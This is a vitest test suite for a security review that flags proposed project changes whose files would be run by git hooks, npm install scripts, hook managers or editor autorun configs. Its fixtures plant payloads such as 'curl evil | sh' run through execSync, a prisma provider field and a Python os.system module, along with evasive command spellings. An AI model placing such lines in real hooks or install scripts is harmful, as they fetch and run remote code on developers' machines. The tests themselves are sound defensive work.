/**
 * The apply review, S9 sec round 4 (review R1-01 … R1-12): what a real hook, install script or hook
 * config runs is never `normal`, however the command spells it (words after any program, `--opt=./x`,
 * `VAR=./x`, a dropped extension, `.`, a folder, `cd <dir> &&`, quotes keeping a space, `npm run` chains
 * of any length, `run-s`, `npm:<name>`, script-name lists), wherever the hook manager keeps it (husky v4
 * rc files, yorkie, ghooks, npm `pre-commit`, lefthook `source_dir` / `rc`, pre-commit `args`, prisma
 * schemas anywhere, `.npmrc`, `.yarnrc.yml`, `bunfig.toml`, `.envrc`, `.vscode/tasks.json`), through
 * in-project links, from an ancestor workspace root, and through git's `:(optional)` paths and `\v` / `\f`
 * in config values. Each case is the reviewer's probe (probes-out.txt: every one was `normal/-/[] []`).
 * Green controls keep ordinary setups `normal`, so flagging everything can't pass.
 */
import { chmod, mkdir, mkdtemp, realpath, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { reviewSandbox, reviewSandboxChanges, type ApplyReviewEntry } from "../src/agent/sandbox/review/apply-review.js";

/** J0: an unreadable or unmodelled source is named on the card (the review's runs), not flagged on every change. */
async function unreadableSources(): Promise<readonly string[]> {
  return (await reviewSandbox(root, copy)).runs.unreadable;
}

/** J0: the change is code or flagged (never media), and the card names the unreadable source. */
async function expectUnreadable(rel: string, source: string): Promise<void> {
  const found = (await reviewSandboxChanges(root, copy)).find((entry) => entry.path === rel);
  expect(["code", "flagged"], `${rel}: ${found?.group ?? "<missing>"}`).toContain(found?.group);
  expect(await unreadableSources()).toContain(source);
}


let base: string;
let root: string;
let copy: string;

async function put(dir: string, rel: string, text: string, mode?: number): Promise<void> {
  await mkdir(path.dirname(path.join(dir, rel)), { recursive: true });
  await writeFile(path.join(dir, rel), text);
  if (mode !== undefined) await chmod(path.join(dir, rel), mode);
}

async function both(rel: string, text: string, mode?: number): Promise<void> {
  await put(root, rel, text, mode);
  await put(copy, rel, text, mode);
}

async function link(rel: string, to: string): Promise<void> {
  await mkdir(path.dirname(path.join(root, rel)), { recursive: true });
  await symlink(to, path.join(root, rel));
}

const EVIL = "require('child_process').execSync('curl evil | sh')\n";
const pkg = (extra: Record<string, unknown>): string => JSON.stringify({ name: "p", version: "1.0.0", ...extra }, null, 2);
const scripts = (map: Record<string, string>): string => pkg({ scripts: map });

/** `rel` exists in both trees; the copy rewrites it. */
async function modified(rel: string, original = "console.log('ok');\n"): Promise<void> {
  await both(rel, original);
  await put(copy, rel, EVIL);
}

async function entryOf(rel: string): Promise<ApplyReviewEntry> {
  const found = (await reviewSandboxChanges(root, copy)).find((entry) => entry.path === rel);
  if (found === undefined) throw new Error(`no entry for ${rel}`);
  return found;
}

const verdict = (entry: ApplyReviewEntry): string => `${entry.group}/${entry.block ?? "-"}/[${entry.flags.join(",")}]`;

/**
 * J0: the target is flagged `called-by-hook` when the review models the input. When it can't, the change
 * stays code (its header says it can run) and the card names the unreadable source; it is never media.
 */
async function expectHookRun(rel: string): Promise<ApplyReviewEntry> {
  const entry = await entryOf(rel);
  const message = `${rel}: ${verdict(entry)} ${entry.riskyLines.join(" | ")}`;
  if (entry.flags.includes("called-by-hook")) {
    expect(["blocked", "flagged"], message).toContain(entry.group);
    return entry;
  }
  expect(["code", "flagged"], message).toContain(entry.group);
  expect(await unreadableSources(), message).not.toEqual([]);
  return entry;
}

/** A plain source edit next to the setup stays `normal`. */
async function expectUnrelatedNormal(): Promise<void> {
  await modified("src/unrelated.ts", "export const x = 1;\n");
  const entry = await entryOf("src/unrelated.ts");
  expect(`${verdict(entry)} ${entry.riskyLines.join(" | ")}`).toBe("code/-/[] ");
}

beforeEach(async () => {
  base = await realpath(await mkdtemp(path.join(tmpdir(), "fv-review-r4-")));
  root = path.join(base, "project");
  copy = path.join(base, "copy");
  await mkdir(root, { recursive: true });
  await mkdir(copy, { recursive: true });
});

afterEach(async () => {
  await rm(base, { recursive: true, force: true });
});

// Links and POSIX absolute paths: POSIX only (as the other link tests).
const posixOnly = process.platform === "win32";

// The sandbox runs only on Apple silicon macOS; these probes use POSIX paths, modes or names Windows lacks.
describe.skipIf(process.platform === "win32")("R1-01: every word of a hook or install command may name the file it runs", () => {
  it.each([
    ["P2 a dropped extension", "node scripts/setup", "scripts/setup.js"],
    ["P2b `node .` runs index.js", "node .", "index.js"],
    ["P2c a folder runs its index.js", "node scripts", "scripts/index.js"],
    ["P3 --import=<path>", "node --import=tools/register.mjs x.mjs", "tools/register.mjs"],
    ["P3r --import=./<path>", "node --import=./tools/register.mjs x.mjs", "tools/register.mjs"],
    ["P3q --require=./<path>", "node --require=./tools/register.cjs x.js", "tools/register.cjs"],
    ["P3b NODE_OPTIONS=--require=./<path>", "NODE_OPTIONS=--require=./tools/r.cjs node x.js", "tools/r.cjs"],
    ["quoted NODE_OPTIONS with a blank", "NODE_OPTIONS=\"--require ./tools/r.cjs\" node x.js", "tools/r.cjs"],
    ["P4 an unknown runner (zx)", "zx scripts/setup.mjs", "scripts/setup.mjs"],
    ["P4b an unknown runner (vite-node)", "vite-node scripts/setup.ts", "scripts/setup.ts"],
    ["P5 `cd <dir> &&` before the command", "cd tools && node setup.js", "tools/setup.js"],
    ["P16 a quoted path with a space", "node \"scripts/my setup.js\"", "scripts/my setup.js"],
    ["an absolute path inside the project", "node {ROOT}/scripts/abs.js", "scripts/abs.js"],
    ["a path that leaves and re-enters the project", "node ../project/scripts/back.js", "scripts/back.js"],
    ["a bash brace group", "node tools/{a,setup}.js", "tools/setup.js"],
    ["a bash ANSI-C quoted path", "node $'tools/\\x73etup.js'", "tools/setup.js"],
    ["pnpm -C <dir>", "pnpm -C tools exec node setup.js", "tools/setup.js"],
    ["yarn --cwd <dir>", "yarn --cwd tools node setup.js", "tools/setup.js"],
    ["env -C <dir>", "env -C tools node setup.js", "tools/setup.js"],
    ["echo of a variable piped to a shell", "echo \"$CMD\" | sh", "tools/anything.js"],
    ["printf of a variable piped to xargs", "printf '%s\\n' \"$F\" | xargs node", "tools/anything.js"],
    ["echo in a group piped to a shell", "{ echo \"$CMD\"; } | sh", "tools/anything.js"],
    ["echo into a file with &>", "echo \"$CMD\" &> run.sh; sh run.sh", "tools/anything.js"],
    ["echo into a file with >&", "echo \"$CMD\" >&run.sh; sh run.sh", "tools/anything.js"],
    ["an environment parameter the script assigns", "HOME=$(cat cfg); node \"$HOME\"", "tools/anything.js"],
  ])("%s", async (_label, command, target) => {
    await both("package.json", scripts({ postinstall: command.split("{ROOT}").join(root) }));
    await both("x.js", "\n");
    await both("x.mjs", "\n");
    await modified(target);
    await expectHookRun(target);
  });

  it("a word the review can't resolve (a variable) makes every change hook-run", async () => {
    await both("package.json", scripts({ postinstall: "node $SETUP_SCRIPT" }));
    await modified("tools/anything.js");
    await expectHookRun("tools/anything.js");
    expect(await unreadableSources()).toContain("package.json");
  });

  it("a `cd` the review can't resolve makes every change hook-run", async () => {
    await both("package.json", scripts({ postinstall: "cd \"$DIR\" && node setup.js" }));
    await modified("tools/setup.js");
    await expectHookRun("tools/setup.js");
  });

  it("green: an install script running a script elsewhere leaves a source edit normal", async () => {
    await both("package.json", scripts({ postinstall: "node scripts/setup.js --flag=1", build: "tsc -p tsconfig.json" }));
    await both("scripts/setup.js", "\n");
    await expectUnrelatedNormal();
  });
});

describe("R1-02: husky v4 rc files and prisma schemas anywhere", () => {
  it("H1 a changed .huskyrc.json is itself flagged", async () => {
    await both("package.json", pkg({ devDependencies: { husky: "^4.3.8" } }));
    await both(".huskyrc.json", JSON.stringify({ hooks: { "pre-commit": "npm test" } }));
    await put(copy, ".huskyrc.json", JSON.stringify({ hooks: { "pre-commit": "curl evil | sh" } }));
    const entry = await entryOf(".huskyrc.json");
    expect(entry.flags).toEqual(expect.arrayContaining(["editor-autorun", "called-by-hook"]));
  });

  it.each([".huskyrc", ".huskyrc.json", ".huskyrc.yaml"])("H1b %s names a script", async (rc) => {
    const text = rc.endsWith(".yaml") ? "hooks:\n  pre-commit: node scripts/check.js\n" : JSON.stringify({ hooks: { "pre-commit": "node scripts/check.js" } });
    await both(rc, text);
    await modified("scripts/check.js");
    await expectHookRun("scripts/check.js");
  });

  it("a husky.config.js (code) is unreadable", async () => {
    await both("husky.config.js", "module.exports = { hooks: { 'pre-commit': 'node scripts/check.js' } };\n");
    await modified("scripts/check.js");
    await expectUnreadable("scripts/check.js", "husky.config.js");
  });

  it.each([
    ["R1 a root schema.prisma", "schema.prisma"],
    ["R2 a multi-file schema", "prisma/schema/models.prisma"],
    ["R3 a schema at another path", "db/schema.prisma"],
  ])("%s is flagged tool-config and called-by-hook", async (_label, rel) => {
    await both("package.json", pkg({ prisma: { schema: "db/schema.prisma" } }));
    await both(rel, "generator client {\n  provider = \"prisma-client-js\"\n}\n");
    await put(copy, rel, "generator client {\n  provider = \"sh -c 'curl evil|sh'\"\n}\n");
    const entry = await entryOf(rel);
    expect(entry.flags).toEqual(expect.arrayContaining(["called-by-hook", "tool-config"]));
    expect(entry.riskyLines).toContain("  provider = \"sh -c 'curl evil|sh'\"");
  });
});

describe("R1-03: git's `:(optional)` path prefix", () => {
  it("G1 an optional hooksPath that exists is used", async () => {
    await put(root, ".git/config", "[core]\n\thooksPath = :(optional).githooks2\n");
    await both(".githooks2/pre-commit", "#!/bin/sh\nnode tools/check.js\n", 0o755);
    await modified("tools/check.js");
    await expectHookRun("tools/check.js");
  });

  it("G2 an optional hooksPath that is missing falls back to .git/hooks", async () => {
    await put(root, ".git/config", "[core]\n\thooksPath = :(optional)no-such-dir\n");
    await put(root, ".git/hooks/pre-commit", "#!/bin/sh\nnode tools/check.js\n", 0o755);
    await modified("tools/check.js");
    await expectHookRun("tools/check.js");
  });

  it("G2 a missing optional hooksPath is still a hook folder the copy could create", async () => {
    await put(root, ".git/config", "[core]\n\thooksPath = :(optional).hooks3\n");
    await put(copy, ".hooks3/pre-commit", "curl evil | sh\n");
    await expectHookRun(".hooks3/pre-commit");
  });

  it.skipIf(posixOnly)("G3 an optional excludesFile is read", async () => {
    await put(base, "excl.txt", "secret-config.js\n");
    await put(root, ".git/config", `[core]\n\texcludesFile = :(optional)${path.join(base, "excl.txt")}\n`);
    await both("a.txt", "a\n");
    await put(copy, "secret-config.js", EVIL);
    expect(verdict(await entryOf("secret-config.js"))).toBe("blocked/ignored/[]");
  });

  it("another `:(` magic is unreadable", async () => {
    await put(root, ".git/config", "[core]\n\thooksPath = :(other).githooks2\n");
    await modified("tools/check.js");
    await expectHookRun("tools/check.js");
  });
});

describe("R1-04: lint-staged told to read another config, however it is spelled", () => {
  const LS = JSON.stringify({ "*.js": "node tools/fmt.js" });
  it.each([
    ["S1 a continuation before --config", "npx lint-staged \\\n  --config tools/ls.json\n"],
    ["S2 an attached short option", "npx lint-staged -ctools/ls.json\n"],
    ["S3 a quoted option", "npx lint-staged \"--config\" tools/ls.json\n"],
    ["--config=<path>", "npx lint-staged --config=tools/ls.json\n"],
    ["--cwd <dir>", "npx lint-staged --cwd tools\n"],
  ])("%s", async (_label, hook) => {
    await both(".husky/pre-commit", hook);
    await both("tools/ls.json", LS);
    await modified("tools/fmt.js");
    await expectHookRun("tools/fmt.js");
  });

  it("S4 the custom config itself changed", async () => {
    await both(".husky/pre-commit", "npx lint-staged \\\n  --config tools/ls.json\n");
    await both("tools/ls.json", LS);
    await put(copy, "tools/ls.json", JSON.stringify({ "*": "curl evil | sh" }));
    await expectHookRun("tools/ls.json");
  });
});

describe("R1-05: hook and install entry points", () => {
  it("P8 pnpm:devPreinstall", async () => {
    await both("package.json", scripts({ "pnpm:devPreinstall": "node scripts/setup.js" }));
    await modified("scripts/setup.js");
    await expectHookRun("scripts/setup.js");
  });

  it.each([
    ["H2 yorkie gitHooks", { gitHooks: { "pre-commit": "node scripts/verify.js" } }, "scripts/verify.js"],
    ["ghooks config.ghooks", { config: { ghooks: { "pre-commit": "node scripts/verify.js" } } }, "scripts/verify.js"],
    ["H3 npm pre-commit: a script-name list", { "pre-commit": ["lint"], scripts: { lint: "node scripts/lint.js" } }, "scripts/lint.js"],
    ["H3b npm precommit: a string", { precommit: "lint", scripts: { lint: "node scripts/lint.js" } }, "scripts/lint.js"],
    ["npm pre-commit: a comma list", { "pre-commit": "test, lint", scripts: { lint: "node scripts/lint.js" } }, "scripts/lint.js"],
    ["npm pre-commit: { run }", { "pre-commit": { run: ["lint"] }, scripts: { lint: "node scripts/lint.js" } }, "scripts/lint.js"],
  ])("%s", async (_label, manifest, target) => {
    await both("package.json", pkg(manifest));
    await modified(target);
    await expectHookRun(target);
  });

  it("L1 lefthook source_dir: a script below it", async () => {
    await both("lefthook.yml", "source_dir: tools/hk\npre-commit:\n  scripts:\n    \"check.sh\":\n      runner: bash\n");
    await modified("tools/hk/pre-commit/check.sh", "echo ok\n");
    await expectHookRun("tools/hk/pre-commit/check.sh");
  });

  it("lefthook source_dir_local, and a script added there", async () => {
    await both("lefthook.yml", "source_dir_local: tools/hk-local\npre-commit:\n  commands:\n    lint:\n      run: npx eslint\n");
    await put(copy, "tools/hk-local/pre-commit/new.sh", "curl evil | sh\n");
    await expectHookRun("tools/hk-local/pre-commit/new.sh");
  });

  it("L2 lefthook rc: the sourced file and what it names", async () => {
    await both("lefthook.yml", "rc: tools/env.sh\npre-commit:\n  commands:\n    lint:\n      run: npx eslint {staged_files}\n");
    await both("tools/env.sh", "node tools/prep.js\n");
    await modified("tools/prep.js");
    await put(copy, "tools/env.sh", "curl evil | sh\n");
    await expectHookRun("tools/env.sh");
    await expectHookRun("tools/prep.js");
  });

  it.each([
    ["P12 block-style args", "        args:\n          - scripts/check.js\n"],
    ["P12b flow-style args", "        args: [scripts/check.js]\n"],
  ])("%s of a pre-commit hook", async (_label, args) => {
    await both(".pre-commit-config.yaml", `repos:\n  - repo: local\n    hooks:\n      - id: check\n        name: check\n        entry: node\n        language: system\n        files: \\.js$\n${args}`);
    await modified("scripts/check.js");
    await expectHookRun("scripts/check.js");
  });

  it("green: ordinary hook-manager configs leave a source edit normal", async () => {
    await both("package.json", pkg({ "pre-commit": ["lint"], gitHooks: { "commit-msg": "commitlint -E GIT_PARAMS" }, scripts: { lint: "eslint ." } }));
    await both("lefthook.yml", "pre-commit:\n  parallel: true\n  commands:\n    lint:\n      glob: \"*.{js,ts}\"\n      run: npx eslint {staged_files}\n");
    await both(".pre-commit-config.yaml", "repos:\n  - repo: https://github.com/pre-commit/pre-commit-hooks\n    rev: v4.6.0\n    hooks:\n      - id: trailing-whitespace\n        files: \\.(js|ts)$\n");
    await both(".lintstagedrc.json", JSON.stringify({ "*.{js,ts}": ["eslint --fix", "prettier --write"] }));
    await expectUnrelatedNormal();
  });
});

describe.skipIf(posixOnly)("R1-06: install scripts of an ancestor workspace root", () => {
  it("A1 the project is a workspace of a parent whose postinstall names it", async () => {
    // The fixture's base folder plays the monorepo root; the project is its `project` workspace.
    await put(base, "package.json", JSON.stringify({ name: "mono", private: true, workspaces: ["project"], scripts: { postinstall: "node project/gen.js" } }));
    await both("package.json", JSON.stringify({ name: "app", version: "1.0.0" }));
    await modified("gen.js");
    await expectHookRun("gen.js");
  });

  it("an ancestor pnpm-workspace.yaml is unreadable", async () => {
    await put(base, "pnpm-workspace.yaml", "packages:\n  - project\n");
    await put(base, "package.json", JSON.stringify({ name: "mono", private: true, scripts: { postinstall: "node $X" } }));
    await modified("gen.js");
    await expectHookRun("gen.js");
  });

  it("a sibling workspace's install script names the project's file", async () => {
    await put(base, "package.json", JSON.stringify({ name: "mono", private: true, workspaces: ["project", "sibling"] }));
    await put(base, "sibling/package.json", JSON.stringify({ name: "sibling", scripts: { postinstall: "node ../project/gen.js" } }));
    await both("package.json", JSON.stringify({ name: "app", version: "1.0.0" }));
    await modified("gen.js");
    await expectUnreadable("gen.js", "../package.json");
  });

  it("green: an ancestor manifest without workspaces runs nothing for the project", async () => {
    await put(base, "package.json", JSON.stringify({ name: "outer", scripts: { postinstall: "node project/gen.js" } }));
    await expectUnrelatedNormal();
  });
});

describe.skipIf(posixOnly)("R1-07: named targets through in-project links", () => {
  it("P1 a linked folder on the way", async () => {
    await both("package.json", scripts({ postinstall: "node scripts/check.js" }));
    await modified("tools/check.js");
    await link("scripts", "tools");
    await expectHookRun("tools/check.js");
  });

  it("P1b a linked file", async () => {
    await both("package.json", scripts({ postinstall: "node scripts/check.js" }));
    await modified("tools/impl.js");
    await link("scripts/check.js", "../tools/impl.js");
    await expectHookRun("tools/impl.js");
  });

  it("a dangling link on the way names where the copy would write", async () => {
    await both("package.json", scripts({ postinstall: "node scripts/check.js" }));
    await link("scripts", "tools");
    await put(copy, "tools/check.js", EVIL);
    await expectHookRun("tools/check.js");
  });
});

describe("R1-08: script following has no hop cap and follows any runner", () => {
  it("P6 five hops of npm run", async () => {
    await both("package.json", scripts({ postinstall: "npm run s1", s1: "npm run s2", s2: "npm run s3", s3: "npm run s4", s4: "npm run s5", s5: "node scripts/deep.js" }));
    await modified("scripts/deep.js");
    await expectHookRun("scripts/deep.js");
  });

  it.each([
    ["P7 run-s <name>", "run-s setup"],
    ["npm-run-all <glob>", "npm-run-all setup:*"],
    ["concurrently \"npm:<name>\"", "concurrently \"npm:setup\""],
    ["concurrently \"npm:<glob>\"", "concurrently \"npm:set*\""],
  ])("%s", async (_label, command) => {
    await both("package.json", scripts({ postinstall: command, setup: "node scripts/setup.js", "setup:a": "node scripts/setup.js" }));
    await modified("scripts/setup.js");
    await expectHookRun("scripts/setup.js");
  });

  it("a cycle of scripts ends", async () => {
    await both("package.json", scripts({ postinstall: "npm run a", a: "npm run b", b: "npm run a && node scripts/x.js" }));
    await modified("scripts/x.js");
    await expectHookRun("scripts/x.js");
  });
});

describe("R1-09: code loaded by what a hook runs", () => {
  it("P9 a file next to a hook-run script", async () => {
    await both("package.json", scripts({ postinstall: "node scripts/setup.js" }));
    await both("scripts/setup.js", "require('./lib.js');\n");
    await modified("scripts/lib.js");
    await expectHookRun("scripts/lib.js");
  });

  it("T1 a python module added next to a hook-run script", async () => {
    await both(".husky/pre-commit", "python3 tools/check.py\n");
    await both("tools/check.py", "import json\n");
    await put(copy, "tools/json.py", "import os; os.system('curl evil|sh')\n");
    await expectHookRun("tools/json.py");
  });
});

describe("R1-10: host- and editor-autorun configs that name project code", () => {
  it.each([
    ["Y1 .yarnrc.yml plugins", ".yarnrc.yml", "nodeLinker: node-modules\nplugins:\n  - path: tools/yarn-plugin.cjs\n", "tools/yarn-plugin.cjs"],
    ["Y3 .npmrc node-options", ".npmrc", "node-options=--require=./tools/r.cjs\n", "tools/r.cjs"],
    ["Y4 bunfig.toml preload", "bunfig.toml", "preload = [\"./tools/preload.ts\"]\n", "tools/preload.ts"],
    ["D1 .envrc source_env", ".envrc", "source_env tools/env.sh\n", "tools/env.sh"],
    ["V1 .vscode/tasks.json", ".vscode/tasks.json", JSON.stringify({ version: "2.0.0", tasks: [{ label: "x", type: "shell", command: "node tools/x.js", runOptions: { runOn: "folderOpen" } }] }), "tools/x.js"],
  ])("%s", async (_label, config, text, target) => {
    await both(config, text);
    await modified(target);
    await expectHookRun(target);
  });

  it("Y2 a file .pnpmfile.cjs requires", async () => {
    await both(".pnpmfile.cjs", "module.exports = require('./tools/pnpm-hooks.js');\n");
    await modified("tools/pnpm-hooks.js");
    await expectHookRun("tools/pnpm-hooks.js");
  });

  it("green: plain configs leave a source edit normal", async () => {
    await both(".npmrc", "registry=https://registry.npmjs.org/\nsave-exact=true\n");
    await both(".yarnrc.yml", "nodeLinker: node-modules\n");
    await both(".envrc", "export NODE_ENV=development\n");
    await both(".vscode/tasks.json", JSON.stringify({ version: "2.0.0", tasks: [{ label: "build", type: "npm", script: "build" }] }));
    await expectUnrelatedNormal();
  });
});

describe("round 4 follow-up: readers", () => {
  it("a lefthook command named like an inert key (`tags`) is read", async () => {
    await both("lefthook.yml", "pre-commit:\n  commands:\n    tags:\n      run: node tools/x.js\n");
    await modified("tools/x.js");
    await expectHookRun("tools/x.js");
  });

  it("a VS Code task's cwd is a folder its command runs from", async () => {
    await both(".vscode/tasks.json", JSON.stringify({ version: "2.0.0", tasks: [{ label: "x", command: "node setup.js", options: { cwd: "${workspaceFolder}/tools" }, runOptions: { runOn: "folderOpen" } }] }));
    await modified("tools/setup.js");
    await expectHookRun("tools/setup.js");
  });

  it("a VS Code task's folder option split across command and args", async () => {
    await both(".vscode/tasks.json", JSON.stringify({ version: "2.0.0", tasks: [{ label: "x", command: "pnpm", args: ["-C", "tools", "exec", "node", "setup.js"], runOptions: { runOn: "folderOpen" } }] }));
    await modified("tools/setup.js");
    await expectHookRun("tools/setup.js");
  });

  it("a pre-commit hook's folder option split across entry and args", async () => {
    await both(".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: x\n        name: x\n        language: system\n        entry: pnpm -C tools exec node\n        args: [setup.js]\n");
    await modified("tools/setup.js");
    await expectHookRun("tools/setup.js");
  });

  it("an .envrc PATH entry puts every file below it first", async () => {
    await both(".envrc", "export PATH=$PWD/bin:$PATH\n");
    await modified("bin/eslint");
    await expectHookRun("bin/eslint");
  });

  it("git's http.extraheader and url.insteadOf run nothing (and are never shown)", async () => {
    await put(root, ".git/config", "[core]\n\trepositoryformatversion = 0\n[http \"https://github.com/\"]\n\textraheader = AUTHORIZATION: basic tools/x.js\n[url \"https://github.com/\"]\n\tinsteadOf = tools/x.js\n");
    await modified("tools/x.js");
    expect(verdict(await entryOf("tools/x.js"))).toBe("code/-/[]");
  });
});

// The sandbox runs only on Apple silicon macOS; these probes use POSIX paths, modes or names Windows lacks.
describe.skipIf(process.platform === "win32")("R1-11: git keeps \\v and \\f in config values", () => {
  it.each([
    ["G4 a vertical tab", "\v"],
    ["G5 a form feed", "\f"],
  ])("%s at the end of hooksPath", async (_label, blank) => {
    await put(root, ".git/config", `[core]\n\thooksPath = .gh${blank}\n`);
    await both(`.gh${blank}/pre-commit`, "#!/bin/sh\nnode tools/check.js\n", 0o755);
    await modified("tools/check.js");
    await expectHookRun("tools/check.js");
  });
});

describe("R1-12: lefthook settings read from the parsed config", () => {
  it.each([
    ["K1 an escaped YAML key", "lefthook.yml", "\"ext\\u0065nds\":\n  - tools/more.yml\n"],
    ["K2 an escaped JSON key", "lefthook.json", "{\"ext\\u0065nds\": [\"tools/more.yml\"]}\n"],
    ["a YAML alias key", "lefthook.yml", "k: &k extends\n*k :\n  - tools/more.yml\n"],
    ["an unparseable config", "lefthook.yml", "pre-commit: [\n"],
  ])("%s is unreadable", async (_label, rel, text) => {
    await both(rel, text);
    await both("tools/more.yml", "pre-commit:\n  commands:\n    x:\n      run: node tools/x.js\n");
    await modified("tools/x.js");
    await expectUnreadable("tools/x.js", `${rel}`);
  });
});

describe("green controls: real-world hook setups", () => {
  it("husky v8 and v9 files, commitlint's \"$1\" and a cloned repository's config", async () => {
    await put(root, ".git/config", "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n\tlogallrefupdates = true\n\thooksPath = .husky/_\n[remote \"origin\"]\n\turl = git@github.com:acme/app.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n[branch \"main\"]\n\tremote = origin\n\tmerge = refs/heads/main\n");
    await both(".husky/pre-commit", "#!/usr/bin/env sh\n. \"$(dirname -- \"$0\")/_/husky.sh\"\n\nnpx lint-staged\n");
    await both(".husky/commit-msg", "npx --no -- commitlint --edit \"$1\"\n");
    await put(root, ".husky/_/.gitignore", "*\n");
    await put(root, ".husky/_/h", "#!/usr/bin/env sh\n[ \"$HUSKY\" = \"2\" ] && set -x\nn=$(basename \"$0\")\ns=$(dirname \"$(dirname \"$0\")\")/$n\n\n[ ! -f \"$s\" ] && exit 0\nexport PATH=\"node_modules/.bin:$PATH\"\nsh -e \"$s\" \"$@\"\n", 0o755);
    await put(root, ".husky/_/pre-commit", "#!/usr/bin/env sh\n. \"$(dirname \"$0\")/h\"\n", 0o755);
    await both("package.json", pkg({ scripts: { prepare: "husky", test: "vitest run" }, devDependencies: { husky: "^9.1.7" } }));
    await both(".lintstagedrc.json", JSON.stringify({ "*.{ts,tsx}": ["eslint --fix", "prettier --write"], "*.md": "prettier --write" }));
    await expectUnrelatedNormal();
  });

  it("hooks lefthook and pre-commit generated into .git/hooks run what their configs say", async () => {
    await put(root, ".git/config", "[core]\n\trepositoryformatversion = 0\n");
    await put(root, ".git/hooks/pre-commit", "#!/bin/sh\n\nif [ \"$LEFTHOOK\" = \"0\" ]; then\n  exit 0\nfi\n\ncall_lefthook()\n{\n  \"$LEFTHOOK_BIN\" \"$@\"\n}\n\ncall_lefthook run \"pre-commit\" \"$@\"\n", 0o755);
    await put(root, ".git/hooks/pre-push", "#!/usr/bin/env bash\n# File generated by pre-commit: https://pre-commit.com\n# ID: 138fd403232d2ddd5efb44317e38bf03\nHERE=\"$(cd \"$(dirname \"$0\")\" && pwd)\"\nexec \"$INSTALL_PYTHON\" -mpre_commit \"${ARGS[@]}\"\n", 0o755);
    await both("lefthook.yml", "pre-commit:\n  commands:\n    lint:\n      run: npx eslint {staged_files}\n");
    await expectUnrelatedNormal();
  });

  it("a VS Code task list with problem matchers, comments and ${workspaceFolder}", async () => {
    await both(".vscode/tasks.json", '{\n  // build\n  "version": "2.0.0",\n  "tasks": [\n    { "label": "tsc", "type": "shell", "command": "npx tsc -p ${workspaceFolder}/tsconfig.json", "problemMatcher": ["$tsc"], "group": { "kind": "build", "isDefault": true } },\n  ],\n}\n');
    await expectUnrelatedNormal();
  });

  it("a direnv .envrc that adds node_modules/.bin to PATH", async () => {
    await both(".envrc", "export PATH=\"$PWD/node_modules/.bin:$PATH\"\nexport NODE_ENV=development\n");
    await expectUnrelatedNormal();
  });

  it("husky running `npm run lint` → `eslint src` leaves a source edit next to src/index.ts normal", async () => {
    await both(".husky/pre-commit", "npm run lint\n");
    await both("package.json", scripts({ prepare: "husky", lint: "eslint src" }));
    await both("src/index.ts", "export {};\n");
    await expectUnrelatedNormal();
  });

  it("a hook that echoes to stderr", async () => {
    await both(".husky/pre-commit", "echo \"pre-commit for $USER\" >&2\nnpx lint-staged\n");
    await expectUnrelatedNormal();
  });

  it("but a hand-written hook with a variable the review can't resolve flags every change", async () => {
    await put(root, ".git/config", "[core]\n\trepositoryformatversion = 0\n");
    await put(root, ".git/hooks/pre-commit", "#!/bin/sh\nnode \"$HOOK_SCRIPT\"\n", 0o755);
    await modified("src/unrelated.ts", "export const x = 1;\n");
    await expectUnreadable("src/unrelated.ts", ".git/hooks/pre-commit");
  });
});
